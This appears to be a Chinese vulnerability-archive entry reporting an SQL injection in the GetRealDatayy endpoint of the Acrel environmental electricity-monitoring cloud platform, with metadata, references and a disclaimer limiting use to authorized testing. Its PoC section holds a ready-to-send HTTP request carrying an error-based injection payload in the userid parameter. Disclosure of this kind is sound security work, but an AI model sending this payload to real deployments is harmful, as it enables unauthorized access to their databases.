---
title: 安科瑞环保用电监管云平台 GetRealDatayy 存在SQL注入
cve: ''
severity: 中危
type: SQL注入
vendor: ''
product: 安科瑞环保用电监管云平台
published: '2025-09-01'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10097.html
biupoc_url: https://poc.biu.life/ti/HZU6zicvGFK4Bz5zlMVVU2T9pckJ1xyA8Idc6pXrf7N8QjjgqUDtnwF0uSf_dnhUGPFf4a2yN4X3t9SHWsgle9_s9bQhCJ4pQ_DKt26-8SLyyHVKDrHEY7isJjeG
references:
- https://www.ddpoc.com/DVB-2025-10097.html
- https://www.gm7.org/archives/32778
- https://ddpoc.com/DVB-2025-10098.html
- https://www.ddpoc.com/DVB-2026-10955.html
- https://cn-sec.com/archives/3489279.html
---

# 安科瑞环保用电监管云平台 GetRealDatayy 存在SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HZU6zicvGFK4Bz5zlMVVU2T9pckJ1xyA8Idc6pXrf7N8QjjgqUDtnwF0uSf_dnhUGPFf4a2yN4X3t9SHWsgle9_s9bQhCJ4pQ_DKt26-8SLyyHVKDrHEY7isJjeG) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：SQL注入
- **影响产品**：安科瑞环保用电监管云平台
- **收录日期**：2025-09-01
- **PoC 状态**：Public

## 描述

安科瑞环保用电监管云平台 GetRealDatayy 存在SQL注入漏洞，攻击者可构造恶意请求获取数据库敏感信息。

## PoC

```http
GET /MainMonitor/GetRealDatayy?userid='%20AND%20GTID_SUBSET(CONCAT(0x7162717071,(SELECT%20(ELT(4889=4889,1))),0x7171786b71),4889)--%20hnzj HTTP/1.1
```

独立文件：[`pocs/2025/2025_安科瑞环保用电监管云平台-getrealdatayy-存在sql注入.http`](../../pocs/2025/2025_安科瑞环保用电监管云平台-getrealdatayy-存在sql注入.http)


## 参考链接

- https://www.ddpoc.com/DVB-2025-10097.html
- https://www.gm7.org/archives/32778
- https://ddpoc.com/DVB-2025-10098.html
- https://www.ddpoc.com/DVB-2026-10955.html
- https://cn-sec.com/archives/3489279.html
